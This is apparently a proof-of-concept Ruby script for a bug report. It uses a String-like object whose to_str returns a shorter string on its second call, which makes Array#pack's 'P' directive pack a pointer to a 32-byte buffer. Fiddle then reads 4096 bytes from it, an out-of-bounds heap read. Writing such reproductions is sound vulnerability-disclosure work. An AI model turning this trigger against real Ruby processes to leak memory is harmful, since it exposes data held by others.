# frozen_string_literal: true

require "fiddle"

class ChangingString
  attr_reader :calls, :short_value

  def initialize(first, second)
    @first = first
    @short_value = second
    @calls = 0
  end

  def to_str
    @calls += 1
    @calls == 1 ? @first : @short_value
  end
end

requested = 4096

# Control: both conversions return a sufficiently long String.
control = ChangingString.new("A" * requested, "C" * requested)
control_packed = [control].pack("P#{requested}")
raise "control to_str count=#{control.calls}" unless control.calls == 2
control_ptr = control_packed.unpack1("J")
control_bytes = Fiddle::Pointer.new(control_ptr).to_s(requested)
raise "control pointer did not reference second conversion" unless control_bytes == "C" * requested

puts "CONTROL=PASS"
puts "to_str_calls=#{control.calls}"

# Trigger: the first conversion passes P's length check, but the second
# conversion supplies a much shorter String whose pointer is packed.
victim = ChangingString.new("A" * requested, "B" * 32)
packed = [victim].pack("P#{requested}")
raise "unexpected to_str count=#{victim.calls}" unless victim.calls == 2

pointer = packed.unpack1("J")
puts "requested_P_length=#{requested}"
puts "first_conversion_length=#{requested}"
puts "second_conversion_length=#{victim.short_value.bytesize}"
puts "to_str_calls=#{victim.calls}"
puts "packed_pointer_bytes=#{packed.bytesize}"
puts "RESULT=ABOUT_TO_READ_PAST_SECOND_STRING"

# Fiddle models a native consumer dereferencing the P pointer for the length
# promised by the format. Under ASan this should expose the short backing
# allocation if Array#pack emitted the second conversion's pointer.
data = Fiddle::Pointer.new(pointer).to_s(requested)
puts "native_read_length=#{data.bytesize}"
puts "RESULT=OOB_READ_NOT_DETECTED"
